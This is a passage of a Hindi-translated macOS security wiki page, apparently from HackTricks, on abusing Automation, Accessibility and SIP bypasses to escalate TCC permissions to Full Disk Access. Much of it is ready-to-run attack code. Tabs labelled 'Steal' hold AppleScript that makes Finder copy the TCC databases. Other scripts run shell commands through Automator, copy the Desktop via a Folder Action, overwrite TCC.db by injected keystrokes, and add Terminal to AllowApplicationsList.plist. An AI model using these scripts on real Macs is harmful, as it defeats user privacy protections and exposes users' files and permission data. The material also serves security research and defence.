यह विशिष्ट TCC अनुमति TCC डेटाबेस में **उस ऐप्लिकेशन को भी निर्दिष्ट करती है जिसे प्रबंधित किया जा सकता है** (इसलिए अनुमति से हर चीज़ को प्रबंधित करने की छूट नहीं मिलती)।

**Finder** एक ऐसा ऐप्लिकेशन है जिसके पास **हमेशा FDA होता है** (भले ही यह UI में दिखाई न दे), इसलिए यदि आपको इस पर **Automation** के विशेषाधिकार प्राप्त हैं, तो आप इसके विशेषाधिकारों का दुरुपयोग करके **इससे कुछ कार्रवाइयाँ करवा सकते हैं**।\
इस मामले में, आपके ऐप को **`com.apple.Finder`** पर **`kTCCServiceAppleEvents`** अनुमति की आवश्यकता होगी।<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

रिपोर्ट किए गए एक लेखन-विकल्प में, जब Finder तक Automation पथ उपलब्ध हो, Finder से उपयोगकर्ता की **`com.apple.TCC` डायरेक्टरी का नाम बदलवाया जाता है**। इसके बाद, बदले हुए पथ के अंतर्गत डेटाबेस को एक अस्थायी डायरेक्टरी में कॉपी किया गया, वहाँ संशोधित किया गया, वापस कॉपी किया गया और डायरेक्टरी का नाम पहले जैसा कर दिया गया। नई `kTCCServiceAppleEvents` पंक्ति में **दोनों** की पहचान होनी चाहिए: अनुरोध भेजने वाले बाइनरी और Finder की, और इनमें उनकी कोड आवश्यकताएँ भी शामिल होनी चाहिए; लक्ष्य की पहचान के बिना अनुरोधकर्ता को अनुमति देना इसके बराबर नहीं है। यह तकनीक पथ पर निर्भर करती है, इसलिए यह मानने के बजाय कि Finder Automation मात्र से मनमाने डेटाबेस लेखन की अनुमति मिल जाती है, इसे लक्षित macOS रिलीज़ पर सत्यापित करें।<sup>[[11]](#references)</sup>

> [!WARNING]
> इस अनुमति से आप **Finder से TCC-प्रतिबंधित फ़ोल्डरों तक पहुँचने और आपको फ़ाइलें देने के लिए कह सकते हैं** , लेकिन जहाँ तक मुझे पता है, आप **Finder से मनमाना कोड निष्पादित नहीं करवा पाएँगे** ताकि उसके FDA ऐक्सेस का पूरी तरह दुरुपयोग कर सकें।
>
> इसलिए, आप FDA की सभी क्षमताओं का दुरुपयोग नहीं कर पाएँगे।

Finder पर Automation विशेषाधिकार पाने के लिए TCC प्रॉम्प्ट यह है:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> ध्यान दें कि **Automator** ऐप के पास TCC अनुमति **`kTCCServiceAppleEvents`** होने के कारण, यह Finder जैसे **किसी भी ऐप को नियंत्रित** कर सकता है। इसलिए, Automator को नियंत्रित करने की अनुमति होने पर आप नीचे दिए गए कोड जैसा कोड इस्तेमाल करके **Finder** को भी नियंत्रित कर सकते हैं:

<details>

<summary>Automator के भीतर शेल खोलें</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

**Script Editor ऐप** के साथ भी ऐसा ही होता है; यह Finder को नियंत्रित कर सकता है, लेकिन AppleScript का इस्तेमाल करके आप इसे कोई स्क्रिप्ट चलाने के लिए बाध्य नहीं कर सकते।

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>कुछ TCC तक Automation (SE)

**System Events Folder Actions बना सकता है, और Folder Actions कुछ TCC फ़ोल्डरों** (Desktop, Documents और Downloads) तक पहुँच सकते हैं, इसलिए इस व्यवहार का दुरुपयोग करने के लिए निम्न जैसी स्क्रिप्ट इस्तेमाल की जा सकती है:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>FDA तक Automation (SE) + Accessibility

**`System Events`** पर Automation + Accessibility (`kTCCServicePostEvent` और `kTCCServiceAccessibility` का इस्तेमाल करके) **प्रोसेस को कीस्ट्रोक भेजने** की अनुमति देता है। इस तरह आप Finder का दुरुपयोग करके उपयोगकर्ता का TCC.db बदल सकते हैं या किसी मनमाने ऐप को FDA दे सकते हैं (हालाँकि इसके लिए पासवर्ड माँगा जा सकता है)।

Finder द्वारा उपयोगकर्ता का TCC.db बदलने का उदाहरण:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` से FDA\*

FDA तक विशेषाधिकार बढ़ाने\* या, उदाहरण के लिए, कीलॉगर चलाने के लिए Accessibility अनुमतियों का दुरुपयोग करने वाले कुछ [**पेलोड**](macos-tcc-payloads.md#accessibility) देखने के लिए यह पेज देखें।

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client से FDA**

अगर आपके पास **`kTCCServiceEndpointSecurityClient`** है, तो आपके पास FDA है। बस।

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File से FDA

**`kTCCServiceSystemPolicySysAdminFiles`** किसी उपयोगकर्ता की **`NFSHomeDirectory`** विशेषता को **बदलने** की अनुमति देता है, जिससे उसका होम फ़ोल्डर बदल जाता है और इसलिए **TCC को बायपास करने** की अनुमति मिलती है।<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>उपयोगकर्ता के TCC DB से FDA

उपयोगकर्ता के **TCC** डेटाबेस पर **लिखने की अनुमति** मिलने से आप अपने लिए **`FDA`** अनुमतियाँ **नहीं** दे सकते; केवल सिस्टम डेटाबेस में मौजूद प्रविष्टि ही ऐसा कर सकती है।

लेकिन आप अपने लिए Finder के **`Automation rights to Finder`** **दे** सकते हैं और FDA तक पहुँचने के लिए पिछली तकनीक का दुरुपयोग कर सकते हैं\*।

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA से TCC अनुमतियाँ**

**Full Disk Access** का TCC नाम **`kTCCServiceSystemPolicyAllFiles`** है।

मुझे नहीं लगता कि यह वास्तव में विशेषाधिकार बढ़ाने का तरीका है, लेकिन शायद यह उपयोगी हो: यदि आप FDA वाले किसी प्रोग्राम को नियंत्रित करते हैं, तो आप **उपयोगकर्ता का TCC डेटाबेस बदलकर अपने लिए कोई भी पहुँच दे सकते हैं**। FDA अनुमतियाँ खोने की स्थिति में यह स्थायित्व की तकनीक के रूप में उपयोगी हो सकता है।

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**SIP बायपास से TCC बायपास**

सिस्टम का **TCC डेटाबेस** **SIP** से सुरक्षित है, इसलिए केवल **निर्दिष्ट एंटाइटलमेंट वाली प्रक्रियाएँ ही इसे बदल** पाएँगी। इसलिए, यदि किसी हमलावर को किसी **फ़ाइल** के ज़रिए **SIP बायपास** मिल जाता है (यानी वह SIP द्वारा प्रतिबंधित फ़ाइल में बदलाव कर सकता है), तो वह यह कर सकेगा:

- TCC डेटाबेस की **सुरक्षा हटाएँ** और खुद को TCC की सभी अनुमतियाँ दें। वह उदाहरण के लिए इनमें से किसी भी फ़ाइल का दुरुपयोग कर सकता है:
  - TCC सिस्टम डेटाबेस
  - REG.db
  - MDMOverrides.plist

हालाँकि, **TCC को बायपास करने के लिए इस SIP बायपास का दुरुपयोग** करने का एक और विकल्प है; फ़ाइल `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` उन ऐप्लिकेशनों की अनुमति-सूची है जिन्हें TCC अपवाद की आवश्यकता होती है। इसलिए, यदि कोई हमलावर इस फ़ाइल से **SIP सुरक्षा हटा** सकता है और अपना **ऐप्लिकेशन** जोड़ सकता है, तो वह ऐप्लिकेशन TCC को बायपास कर सकेगा।\
उदाहरण के लिए, टर्मिनल जोड़ने हेतु:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>TCC बायपास


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [macOS TCC.db की गहराई से पड़ताल - Rainforest QA Blog](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - com.apple.macl को ट्रैक करने वाली स्क्रिप्ट (brunerd की Gist)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [com.apple.macl को ट्रैक करना और उससे निपटना](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [macOS की TCC उपयोगकर्ता गोपनीयता सुरक्षा को जानबूझकर और अनजाने में बायपास करना](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [होम डायरेक्टरी बदलना और TCC को बायपास करना, उर्फ़ CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [TCC में SQL इंजेक्शन: और यह (शायद) सुरक्षा जोखिम क्यों नहीं था (इस बार)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [macOS पर TCC.db का स्थान और अधिग्रहण](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [macOS App Sandbox कॉन्फ़िगर करना](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [कैमरा एंटाइटलमेंट](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Apple डिवाइसों के लिए Privacy Preferences Policy Control डिवाइस प्रबंधन पेलोड सेटिंग](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [लुभाने से लेकर सिस्टम में सेंध लगाने तक: macOS घुसपैठ का विश्लेषण](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
